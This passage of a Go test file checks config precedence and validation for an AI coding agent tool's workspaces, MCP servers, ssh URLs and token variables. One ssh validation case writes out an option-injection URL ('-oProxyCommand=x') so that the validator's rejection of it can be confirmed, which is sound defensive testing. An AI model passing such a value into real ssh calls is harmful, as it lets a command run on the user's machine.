		{"a flag over http elsewhere", `{}`, Flags{ServersWorkspace: ptr("http://gh.example")}, "--servers-workspace \"http://gh.example\": http only to a loopback host"},
		{"a flag over http and the file's tls_ca", `{"servers_workspace":{"url":"https://gh.example","tls_ca":"/ca.pem"}}`, Flags{ServersWorkspace: ptr("http://127.0.0.1:7781")}, "servers_workspace.tls_ca is for an https URL"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if _, err := Resolve([]Layer{parse(t, tc.user, false)}, tc.flags, ""); err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Errorf("Resolve: err = %v, want %q", err, tc.want)
			}
		})
	}
	// Two hubs each on a port the system picks are two ports.
	if _, err := Resolve([]Layer{parse(t, `{"workspace":{"hub":{"listen":"127.0.0.1:0","name":"build"}},"servers_workspace":{"hub":{"listen":"127.0.0.1:0","name":"gh"}}}`, false)}, Flags{}, ""); err != nil {
		t.Errorf("two hubs on port 0: %v", err)
	}
	// A server's secret may not be a servers workspace's default token
	// variable either.
	if _, err := Parse([]byte(`{"mcp_servers":{"gh":{"command":"gh-mcp","in":"host","secret_env":["DAX_SERVERS_TUNNEL_TOKEN"]}}}`), "/u/config.json", false); err == nil || !strings.Contains(err.Error(), "is a served workspace's token") {
		t.Errorf("secret_env DAX_SERVERS_TUNNEL_TOKEN: %v", err)
	}
}

// bash_max_output and mcp_max_output are the user's or the default, a
// project's only when lower than what is in force (#172).
// agents_md_budget (#190) is the user's or the default; a project's
// lower one is kept apart, as its bound on its own files, and a higher
// one is no tighter and dropped.
func TestAgentsMDBudgetPrecedence(t *testing.T) {
	user := parse(t, `{"agents_md_budget":131072}`, false)
	lower := parse(t, `{"agents_md_budget":4096}`, true)
	higher := parse(t, `{"agents_md_budget":1048576}`, true)
	for _, tc := range []struct {
		name           string
		layers         []Layer
		total, project int64
	}{
		{"the default", nil, DefaultAgentsMDBudget, 0},
		{"the user's raises it", []Layer{user}, 131072, 0},
		{"a project's lower one bounds its files", []Layer{user, lower}, 131072, 4096},
		{"a project's higher one raises nothing", []Layer{user, higher}, 131072, 0},
		{"nor over the default", []Layer{higher}, DefaultAgentsMDBudget, 0},
	} {
		s, err := Resolve(tc.layers, Flags{}, "")
		if err != nil || s.AgentsMDBudget != tc.total || s.ProjectAgentsMDBudget != tc.project {
			t.Errorf("%s: %d, %d (%v), want %d, %d", tc.name, s.AgentsMDBudget, s.ProjectAgentsMDBudget, err, tc.total, tc.project)
		}
	}
	for _, bad := range []string{`{"agents_md_budget":-1}`, `{"agents_md_budget":100}`, `{"agents_md_budget":2097152}`} {
		for _, project := range []bool{false, true} {
			if _, err := Parse([]byte(bad), "/u/c.json", project); err == nil || !strings.Contains(err.Error(), "agents_md_budget") {
				t.Errorf("%s (project %v): %v", bad, project, err)
			}
		}
	}
}

// snapshot_max_bytes (#191) is the user's, the last user layer that
// sets it, or the default; a project's file is refused, since a raised
// bound puts more of the tree into every session; and it is bounded.
func TestSnapshotMaxBytesPrecedence(t *testing.T) {
	user := parse(t, `{"snapshot_max_bytes":1048576}`, false)
	later := parse(t, `{"snapshot_max_bytes":33554432}`, false)
	for _, tc := range []struct {
		name   string
		layers []Layer
		want   int64
	}{
		{"the default", nil, DefaultSnapshotMaxBytes},
		{"the user's", []Layer{user}, 1048576},
		{"the last user layer's", []Layer{user, later}, 33554432},
		// A layer built some other way than Parse is not taken either.
		{"a project's is not taken", []Layer{user, {Config: Config{SnapshotMaxBytes: 1 << 28}, Project: true}}, 1048576},
	} {
		s, err := Resolve(tc.layers, Flags{}, "")
		if err != nil || s.SnapshotMaxBytes != tc.want {
			t.Errorf("%s: %d (%v), want %d", tc.name, s.SnapshotMaxBytes, err, tc.want)
		}
	}
	if _, err := Parse([]byte(`{"snapshot_max_bytes":1048576}`), "/p/.dax/config.json", true); err == nil || !strings.Contains(err.Error(), "snapshot_max_bytes: a project file may only tighten") {
		t.Errorf("a project's snapshot_max_bytes: %v, want it refused", err)
	}
	for _, bad := range []string{`{"snapshot_max_bytes":-1}`, `{"snapshot_max_bytes":100}`, `{"snapshot_max_bytes":536870912}`} {
		if _, err := Parse([]byte(bad), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "snapshot_max_bytes") {
			t.Errorf("%s: %v", bad, err)
		}
	}
}

// compact is the user's, the last layer's that sets it, 0 a real value; a
// project's file may not set it.
func TestCompactPrecedence(t *testing.T) {
	user := parse(t, `{"compact":60000}`, false)
	off := parse(t, `{"compact":0}`, false)
	n := func(v int) *int { return &v }
	for _, tc := range []struct {
		name   string
		layers []Layer
		want   *int
	}{
		{"none", nil, nil},
		{"the user's", []Layer{user}, n(60000)},
		{"the last user layer's 0", []Layer{user, off}, n(0)},
	} {
		s, err := Resolve(tc.layers, Flags{}, "")
		if err != nil || (s.Compact == nil) != (tc.want == nil) || tc.want != nil && *s.Compact != *tc.want {
			t.Errorf("%s: %v (%v), want %v", tc.name, s.Compact, err, tc.want)
		}
	}
	if _, err := Parse([]byte(`{"compact":60000}`), "/p/.dax/config.json", true); err == nil || !strings.Contains(err.Error(), "compact: a project file may only tighten") {
		t.Errorf("a project's compact: %v, want it refused", err)
	}
	for _, low := range []int{-1, 1, MinCompact - 1} {
		if _, err := Parse(fmt.Appendf(nil, `{"compact":%d}`, low), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), fmt.Sprintf("compact: %d: want %d tokens or more", low, MinCompact)) {
			t.Errorf("compact %d: %v, want it refused with the least value", low, err)
		}
	}
	parse(t, fmt.Sprintf(`{"compact":%d}`, MinCompact), false)
}

func TestOutputCapPrecedence(t *testing.T) {
	user := parse(t, `{"bash_max_output":50000,"mcp_max_output":200000}`, false)
	lower := parse(t, `{"bash_max_output":10000,"mcp_max_output":20000}`, true)
	higher := parse(t, `{"bash_max_output":900000,"mcp_max_output":900000}`, true)
	for _, tc := range []struct {
		name       string
		layers     []Layer
		bash, tool int
	}{
		{"the defaults", nil, DefaultBashMaxOutput, DefaultToolMaxOutput},
		{"the user's", []Layer{user}, 50000, 200000},
		{"a project's lower ones", []Layer{user, lower}, 10000, 20000},
		{"a project's higher ones are no tighter", []Layer{user, higher}, 50000, 200000},
		{"nor over the defaults", []Layer{higher}, DefaultBashMaxOutput, DefaultToolMaxOutput},
	} {
		s, err := Resolve(tc.layers, Flags{}, "")
		if err != nil || s.BashMaxOutput != tc.bash || s.ToolMaxOutput != tc.tool {
			t.Errorf("%s: %d, %d (%v), want %d, %d", tc.name, s.BashMaxOutput, s.ToolMaxOutput, err, tc.bash, tc.tool)
		}
	}
	for _, bad := range []string{`{"bash_max_output":100}`, `{"mcp_max_output":-1}`, `{"bash_max_output":99999999}`} {
		if _, err := Parse([]byte(bad), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "max_output") {
			t.Errorf("%s: %v", bad, err)
		}
	}
}

// #123: servers_workspaces names more servers workspaces, each checked
// as servers_workspace is, with a token variable of its own; a name is
// a DNS label and not servers_workspace's; across them no token, hub
// port or workspace is shared; a project may not name one.
func TestServersWorkspaces(t *testing.T) {
	gh := `"github":{"url":"https://gh.example","token_env":"GH_WS_TOKEN"}`
	slack := `"slack":{"hub":{"listen":"127.0.0.1:7782","name":"slack","token_env":"SLACK_TUNNEL_TOKEN"}}`
	for _, tc := range []struct{ file, want string }{
		{`{"servers_workspaces":{"Git_Hub":{"url":"https://gh.example","token_env":"T"}}}`, `servers_workspaces: "Git_Hub" is not a name`},
		{`{"servers_workspaces":{"servers":{"url":"https://gh.example","token_env":"T"}}}`, "servers_workspaces.servers: the name is servers_workspace's"},
		{`{"servers_workspaces":{"github":{"url":"https://gh.example"}}}`, "servers_workspaces.github.token_env is required"},
		{`{"servers_workspaces":{"slack":{"hub":{"listen":"127.0.0.1:7782","name":"slack"}}}}`, "servers_workspaces.slack.hub.token_env is required"},
		{`{"servers_workspaces":{"github":{"url":"http://gh.example","token_env":"T"}}}`, "servers_workspaces.github.url"},
		{`{"servers_workspaces":{"github":null}}`, "servers_workspaces.github is empty"},
	} {
		if _, err := Parse([]byte(tc.file), "/u/config.json", false); err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: err = %v, want %q", tc.file, err, tc.want)
		}
	}
	if _, err := Parse([]byte(`{"servers_workspaces":{`+gh+`}}`), "/work/proj/.dax/config.json", true); err == nil || !strings.Contains(err.Error(), "servers_workspaces: a project file may only tighten") {
		t.Errorf("a project's servers_workspaces: %v", err)
	}
	user := parse(t, `{"servers_workspace":{"url":"https://other.example"},"servers_workspaces":{`+gh+`,`+slack+`}}`, false)
	s, err := Resolve([]Layer{user}, Flags{}, "")
	if err != nil {
		t.Fatal(err)
	}
	var got []string
	for _, n := range s.Servers() {
		got = append(got, n.Label+" "+n.Name()+" "+n.Ref())
	}
	if want := []string{
		"servers servers_workspace https://other.example",
		"github servers_workspaces.github https://gh.example",
		"slack servers_workspaces.slack " + TunnelRef("slack"),
	}; !slices.Equal(got, want) {
		t.Errorf("servers %q, want %q", got, want)
	}
	if f := s.ServersWorkspaces["github"].Flag(); f != "servers_workspaces.github" {
		t.Errorf("github's flag %q", f)
	}
	for _, tc := range []struct{ name, file, want string }{
		{"a shared token", `{"servers_workspaces":{"a":{"url":"https://a.example","token_env":"SHARED"},"b":{"url":"https://b.example","token_env":"SHARED"}}}`, "servers_workspaces.b.token_env: SHARED is servers_workspaces.a.token_env too"},
		{"servers_workspace's token", `{"servers_workspace":{"url":"https://s.example","token_env":"SHARED"},"servers_workspaces":{"a":{"url":"https://a.example","token_env":"SHARED"}}}`, "servers_workspaces.a.token_env: SHARED is servers_workspace.token_env too"},
		{"one hub port", `{"servers_workspaces":{"a":{"hub":{"listen":"127.0.0.1:7781","name":"a","token_env":"A"}},"b":{"hub":{"listen":"127.0.0.1:7781","name":"b","token_env":"B"}}}}`, `servers_workspaces.b.hub.listen "127.0.0.1:7781": port 7781 is servers_workspaces.a.hub's too`},
		{"one workspace twice", `{"servers_workspaces":{"a":{"url":"https://same.example","token_env":"A"},"b":{"url":"https://SAME.example/","token_env":"B"}}}`, "servers_workspaces.b https://same.example is servers_workspaces.a too"},
	} {
		l := parse(t, tc.file, false)
		if _, err := Resolve([]Layer{l}, Flags{}, ""); err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: %v, want %q", tc.name, err, tc.want)
		}
	}
}

// An events block is the user's alone: a project's file may not have
// events start runs, whether read from a file or built as a layer, and
// a workspace's offered servers take none.
func TestMCPEventsPrecedenceAndValidation(t *testing.T) {
	user := parse(t, `{"mcp_servers":{"ci":{"url":"https://ci.example/mcp","events":{"types":[{"name":"build","arguments":{"repo":"dax"}},{"name":"deploy"}],"session":"dedicated"}}}}`, false)
	s, err := Resolve([]Layer{user, parse(t, `{"mcp_servers":{"lint":{"command":"lint-mcp"}}}`, true)}, Flags{}, "")
	if err != nil {
		t.Fatal(err)
	}
	var got *MCPEvents
	for _, m := range s.MCP {
		if m.Name == "ci" {
			got = m.Events
		}
		if m.Name == "lint" && m.Events != nil {
			t.Error("a server without a block has events")
		}
	}
	if got == nil || len(got.Types) != 2 || got.Session != MCPEventsDedicated || string(got.Types[0].Arguments) != `{"repo":"dax"}` {
		t.Errorf("events = %+v", got)
	}

	if _, err := Parse([]byte(`{"mcp_servers":{"ci":{"command":"x","events":{"types":[{"name":"b"}]}}}}`), "p.json", true); err == nil || !strings.Contains(err.Error(), "a project file may not have events") {
		t.Errorf("a project's events = %v, want refused", err)
	}
	l := Layer{Project: true, Config: Config{MCPServers: map[string]MCPServer{"ci": {Command: "x", Events: &MCPEvents{Types: []MCPEventType{{Name: "b"}}}}}}}
	if _, err := Resolve([]Layer{l}, Flags{}, ""); err == nil || !strings.Contains(err.Error(), "a project file may not have events") {
		t.Errorf("a project's events in Resolve = %v, want refused", err)
	}
	if _, err := ParseOffered([]byte(`{"mcp_servers":{"ci":{"command":"x","events":{"types":[{"name":"b"}]}}}}`), "s.json"); err == nil || !strings.Contains(err.Error(), "events") {
		t.Errorf("an offered server's events = %v, want refused", err)
	}
	for _, tc := range []struct{ name, block, want string }{
		{"no types", `{"types":[]}`, "name at least one"},
		{"no name", `{"types":[{"name":""}]}`, "events.types[0].name"},
		{"a control character", `{"types":[{"name":"a\nb"}]}`, "control"},
		{"arguments not an object", `{"types":[{"name":"a","arguments":[1]}]}`, "JSON object"},
		{"arguments null", `{"types":[{"name":"a","arguments":null}]}`, "JSON object"},
		{"twice", `{"types":[{"name":"a","arguments":{"x":1,"y":2}},{"name":"a","arguments":{"y":2,"x":1}}]}`, "named twice"},
		{"same name, other arguments", `{"types":[{"name":"a","arguments":{"x":1}},{"name":"a","arguments":{"x":2}}]}`, ""},
		{"a session", `{"types":[{"name":"a"}],"session":"other"}`, "events.session"},
		{"a current session", `{"types":[{"name":"a"}],"session":"current"}`, ""},
	} {
		_, err := Parse([]byte(`{"mcp_servers":{"ci":{"command":"x","events":`+tc.block+`}}}`), "u.json", false)
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("%s: %v", tc.name, err)
		case tc.want != "" && (err == nil || !strings.Contains(err.Error(), tc.want)):
			t.Errorf("%s: err = %v, want %q", tc.name, err, tc.want)
		}
	}
}

// herdr is auto by default; the user's config turns it off, and a
// project's off holds over the user's auto. A project's auto is refused
// in Parse (the bad-config table).
func TestHerdrPrecedence(t *testing.T) {
	for _, tc := range []struct {
		name          string
		user, project string
		want          string
	}{
		{"default", `{}`, `{}`, "auto"},
		{"user off", `{"herdr":"off"}`, `{}`, "off"},
		{"user auto", `{"herdr":"auto"}`, `{}`, "auto"},
		{"project off over user auto", `{"herdr":"auto"}`, `{"herdr":"off"}`, "off"},
		{"project silent under user off", `{"herdr":"off"}`, `{}`, "off"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s, err := Resolve([]Layer{parse(t, tc.user, false), parse(t, tc.project, true)}, Flags{}, "")
			if err != nil {
				t.Fatal(err)
			}
			if s.Herdr != tc.want {
				t.Fatalf("herdr %q, want %q", s.Herdr, tc.want)
			}
		})
	}
}

// An ssh URL is the session's workspace: in the user's file or the flag,
// with no token, tls_ca or hub, and never a project's or a servers
// workspace's. It is known by the host and port without the user.
func TestSSHWorkspaceValidation(t *testing.T) {
	for _, tc := range []struct{ file, want string }{
		{`{"workspace":{"url":"ssh://box"}}`, "it names no path"},
		{`{"workspace":{"url":"ssh://me:pw@box/srv"}}`, "it holds a password"},
		{`{"workspace":{"url":"ssh://-oProxyCommand=x/srv"}}`, "which ssh would read as an option"},
		{`{"workspace":{"url":"ssh://box/~other/x"}}`, "only your own home"},
		{`{"workspace":{"url":"ssh://box/srv","token_env":"T"}}`, "workspace.token_env is for an https url"},
		{`{"workspace":{"url":"ssh://box/srv","tls_ca":"/u/ca.pem"}}`, "workspace.tls_ca is for an https url"},
		{`{"workspace":{"url":"ssh://box/srv","hub":{"listen":"127.0.0.1:1","name":"b"}}}`, "give url (dax dials the workspace) or hub"},
		{`{"workspace":{"url":"ssh://box/srv","ssh_env":["A-B"]}}`, `workspace.ssh_env: "A-B" is not a variable name`},
		{`{"api_key_env":"MY_KEY","workspace":{"url":"ssh://box/srv","ssh_env":["MY_KEY"]}}`, "workspace.ssh_env: MY_KEY holds the model's key"},
		{`{"workspace":{"url":"https://box.example","ssh_env":["A"]}}`, "workspace.ssh_env is for an ssh url"},
		{`{"workspace":{"hub":{"listen":"127.0.0.1:1","name":"b"},"ssh_env":["A"]}}`, "workspace.ssh_env is for an ssh url"},
		{`{"servers_workspace":{"url":"ssh://me:pw@box/srv"}}`, "servers_workspace.url: an ssh URL is for the session's workspace"},
		{`{"servers_workspaces":{"a":{"url":"ssh://box/srv"}}}`, "servers_workspaces.a.url: an ssh URL is for the session's workspace"},
	} {
		_, err := Parse([]byte(tc.file), "/u/config.json", false)
		if err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: err = %v, want %q", tc.file, err, tc.want)
		} else if strings.Contains(err.Error(), "pw") {
			t.Errorf("%s: the password is repeated: %v", tc.file, err)
		}
	}
	for _, file := range []string{`{"workspace":{"url":"ssh://box/~/src"}}`, `{"workspace":{"url":"ssh://me@box.example:2222/srv/app","ssh_env":["AWS_PROFILE"]}}`} {
		if _, err := Parse([]byte(file), "/u/config.json", false); err != nil {
			t.Errorf("%s: %v", file, err)
		}
		if _, err := Parse([]byte(file), "/work/proj/.dax/config.json", true); err == nil || !strings.Contains(err.Error(), "workspace: a project file may only tighten") {
			t.Errorf("a project's workspace %s: %v", file, err)
		}
	}
}

// The flag's ssh URL replaces the file's workspace and reads no token;
// its ssh_env is the file's, as token_env is for an https URL.
func TestSSHWorkspacePrecedence(t *testing.T) {
	ssh := parse(t, `{"workspace":{"url":"ssh://me@box:2222/srv/app","ssh_env":["AWS_PROFILE"]}}`, false)
	https := parse(t, `{"workspace":{"url":"https://box.example","token_env":"BOX_TOKEN"}}`, false)
	want := &WorkspaceSettings{URL: "ssh://me@box:2222/srv/app", SSH: &connect.SSHTarget{User: "me", Host: "box", Port: "2222", Path: "/srv/app"}, SSHEnv: []string{"AWS_PROFILE"}}
	s, err := Resolve([]Layer{ssh}, Flags{}, "")
	if err != nil || !reflect.DeepEqual(s.Workspace, want) {
		t.Fatalf("file: %+v, %v", s.Workspace, err)
	}
	if got := s.Workspace.Ref(); got != "ssh://box:2222" {
		t.Errorf("Ref() = %q", got)
	}
	if !HasWorkspace(ssh, Flags{}) || HasExecutor(ssh, Flags{}) {
		t.Error("HasWorkspace or HasExecutor of the file's ssh workspace")
	}
	s, err = Resolve([]Layer{ssh}, Flags{Workspace: ptr(" ssh://other/~/x ")}, "")
	other := &WorkspaceSettings{URL: "ssh://other/~/x", SSH: &connect.SSHTarget{Host: "other", Path: "x", Home: true}, SSHEnv: []string{"AWS_PROFILE"}}
	if err != nil || !reflect.DeepEqual(s.Workspace, other) {
		t.Fatalf("the flag over an ssh file: %+v, %v", s.Workspace, err)
	}
	s, err = Resolve([]Layer{https}, Flags{Workspace: ptr("ssh://[::1]/srv")}, "")
	six := &WorkspaceSettings{URL: "ssh://[::1]/srv", SSH: &connect.SSHTarget{Host: "::1", Path: "/srv"}}
	if err != nil || !reflect.DeepEqual(s.Workspace, six) || s.Workspace.Ref() != "ssh://[::1]" {
		t.Fatalf("an ssh flag over an https file: %+v, %v", s.Workspace, err)
	}
	for _, tc := range []struct {
		name  string
		user  Layer
		flags Flags
		err   string
	}{
		{"an https flag over ssh_env", ssh, Flags{Workspace: ptr("https://box.example")}, "your config's workspace.ssh_env is for an ssh URL"},
		{"an ssh flag over tls_ca", parse(t, `{"workspace":{"url":"https://box.example","tls_ca":"/u/ca.pem"}}`, false), Flags{Workspace: ptr("ssh://box/srv")}, "your config's workspace.tls_ca is for an https URL"},
		{"a bad ssh flag", Layer{}, Flags{Workspace: ptr("ssh://box")}, "--workspace: ssh URL"},
		{"an ssh servers workspace flag", Layer{}, Flags{ServersWorkspace: ptr("ssh://box/srv")}, "--servers-workspace: an ssh URL is for the session's workspace"},
		{"ssh and a box", parse(t, `{"box":{}}`, false), Flags{Workspace: ptr("ssh://box/srv")}, "your config's box"},
		{"ssh and --executor", Layer{}, Flags{Workspace: ptr("ssh://box/srv"), Executor: ptr("x y")}, "--executor and --workspace both"},
		{"the key in ssh_env, by a layer of its own", parse(t, `{"provider":"openresponses","base_url":"https://x","api_key_env":"AWS_PROFILE"}`, false), Flags{}, "workspace.ssh_env: AWS_PROFILE holds the model's key"},
		{"a peer's token in ssh_env", parse(t, `{"peers":{"p":{"url":"https://p.example","token_env":"AWS_PROFILE"}}}`, false), Flags{}, "workspace.ssh_env: AWS_PROFILE holds peer p's token"},
		{"a server's secret in ssh_env", parse(t, `{"mcp_servers":{"m":{"command":"m","in":"host","secret_env":["AWS_PROFILE"]}}}`, false), Flags{}, "workspace.ssh_env: AWS_PROFILE is MCP server m's secret"},
	} {
		layers := []Layer{tc.user}
		if strings.Contains(tc.err, "workspace.ssh_env: AWS_PROFILE") {
			layers = []Layer{tc.user, ssh}
		}
		if _, err := Resolve(layers, tc.flags, ""); err == nil || !strings.Contains(err.Error(), tc.err) {
			t.Errorf("%s: %v, want %q", tc.name, err, tc.err)
		}
	}
}

// The config file the advice for another dax's persistent place has the
// person write (internal/boxplace): it holds the box's lifetime and mode
// alone, and with --box it asks for that place.
func TestTheConfigThatReachesAPersistentPlace(t *testing.T) {
	for _, mode := range []string{"clone", "rw"} {
		user := parse(t, `{"box":{"lifetime":"persistent","mode":"`+mode+`"}}`, false)
		bs, err := BoxOf(user, Flags{Box: ptr(true)})
		if err != nil || bs.Lifetime != BoxLifetimePersistent || bs.Mode != mode {
			t.Errorf("mode %s: %+v, %v", mode, bs, err)
		}
	}
}

// project_file is off by default, the user's alone (a project's file is refused, since it
// would make the project's own checks and text count), and "on" or "off" only.
func TestProjectFile(t *testing.T) {
	resolve := func(layers ...Layer) bool {
		s, err := Resolve(layers, Flags{}, "")
		if err != nil {
			t.Fatal(err)
		}
		return s.ProjectFile
	}
	if resolve() {
		t.Error("project_file is on by default")
	}
	if !resolve(parse(t, `{"project_file":"on"}`, false)) {
		t.Error("the user's on")
	}
	if resolve(parse(t, `{"project_file":"on"}`, false), parse(t, `{"project_file":"off"}`, false)) {
		t.Error("the later user file's off")
	}
	if _, err := Parse([]byte(`{"project_file":"on"}`), "/p/.dax/config.json", true); err == nil || !strings.Contains(err.Error(), "project_file: a project file may only tighten") {
		t.Errorf("a project's project_file: %v", err)
	}
	if _, err := Parse([]byte(`{"project_file":"maybe"}`), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "project_file") {
		t.Errorf("a junk value: %v", err)
	}
}
